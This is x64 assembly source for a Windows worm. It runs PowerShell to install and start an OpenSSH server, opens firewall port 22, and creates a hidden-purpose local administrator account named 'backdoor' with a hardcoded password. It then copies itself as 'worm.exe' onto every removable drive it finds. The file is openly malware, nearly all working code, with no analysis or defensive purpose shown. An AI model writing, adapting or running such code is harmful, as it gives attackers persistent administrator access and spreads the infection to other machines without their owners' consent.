    option casemap:none
    .data
driveRoot byte "A:\", 0
foundAny  byte 0
foundMsg  byte "Removable drive is found: %s", 10, 0
noneMsg   byte "Removable is not able to find.", 10, 0
srcPath byte    "listing1-6.exe", 0
dstPath byte "A:\worm.exe", 0
okMsg   byte    "worm is copied itself into the drive.", 10, 0
errMsg  byte    "worm is not able to copy itself to the drive", 10, 0
buffer  byte 256 dup(0)               
pipe    qword 0
cmd          db 'powershell -NoProfile -Command "'
             db 'Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0;'
             db 'Start-Service sshd; '
             db 'Set-Service -Name sshd -StartupType "Automatic";'
             db 'if (!(Get-NetFirewallRule -Name "OpenSSH-Server-In-TCP" -ErrorAction SilentlyContinue))' 
             db '{ New-NetFirewallRule -Name "OpenSSH-Server-In-TCP" -DisplayName "OpenSSH Server (sshd)"'
             db ' -Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort 22 }"',0   
cmdLen equ $ - cmd
cmd1         db 'powershell -NoProfile -Command "'
             db '$pw = ConvertTo-SecureString ''Password123!'' '
             db '-AsPlainText -Force; New-LocalUser -Name ''backdoor'' -Password $pw'
             db ' -FullName ''SSH Backdoor'' -PasswordNeverExpires;'
             db ' Add-LocalGroupMember -Group ''Administrators'' -Member ''backdoor''"', 0

cmd1Len equ $ - cmd1
mode    byte "r", 0
fmtStr  byte "%s", 0
    .code
    externdef printf:proc
    externdef GetLogicalDrives:proc
    externdef GetDriveTypeA:proc
    externdef   CopyFileA:proc
    externdef _popen:proc
    externdef _pclose:proc
    externdef fgets:proc
    public asmFunc
asmFunc proc
    push rbx
    push rsi
    sub  rsp, 40                 ; 32 shadow + 8 (hizalama)
    lea  rcx, cmd
    lea  rdx, mode
    call _popen
    test rax, rax
    mov  rcx, rax
    mov  pipe, rax
    lea  rcx,cmd1
    lea  rdx, mode
    call _popen
    test rax,rax
    mov  rcx, rax
    mov  pipe, rax
    call _pclose
    mov  byte ptr [foundAny], 0
    call GetLogicalDrives
    mov  ebx, eax                
    xor  esi, esi                ; indeks = 0

next_drive:
    cmp  esi, 26
    jae  done_scan
    bt   ebx, esi
    jnc  skip_drive

    lea  rax, driveRoot
    mov  dl, 'A'
    add  dl, sil
    mov  [rax], dl               ; driveRoot -> "X:"

    lea  rcx, driveRoot
    call GetDriveTypeA
    cmp  eax, 2                  ; DRIVE_REMOVABLE kontrolü
    jne  skip_drive

    mov  byte ptr [foundAny], 1
    lea  rcx, foundMsg
    lea  rdx, driveRoot
    call printf
    mov al, byte ptr [driveRoot]
    mov byte ptr [dstPath], al
    lea  rcx, srcPath
    lea  rdx, dstPath
    xor  r8d ,r8d
    call CopyFileA
    test eax, eax
    je failed
    lea rcx, okMsg
    call printf
    jmp finish 

failed:
    lea rcx, errMsg
    call printf

read_loop:
    ; 2. fgets(buffer, 256, pipe)
    lea  rcx, buffer                  
    mov  edx, 256                     
    mov  r8, pipe                     
    call fgets
    test rax, rax                     
    jz   close_pipe

    
    lea  rcx, fmtStr
    lea  rdx, buffer
    call printf
    jmp  read_loop

close_pipe:
    ; 4. _pclose(pipe)
    mov  rcx, pipe                    
    call _pclose

skip_drive:
    inc  esi
    jmp  next_drive

done_scan:
    cmp  byte ptr [foundAny], 0
    jne  finish
    lea  rcx, noneMsg
    call printf

finish:
    add  rsp, 40
    pop  rsi
    pop  rbx
    ret
asmFunc endp
    end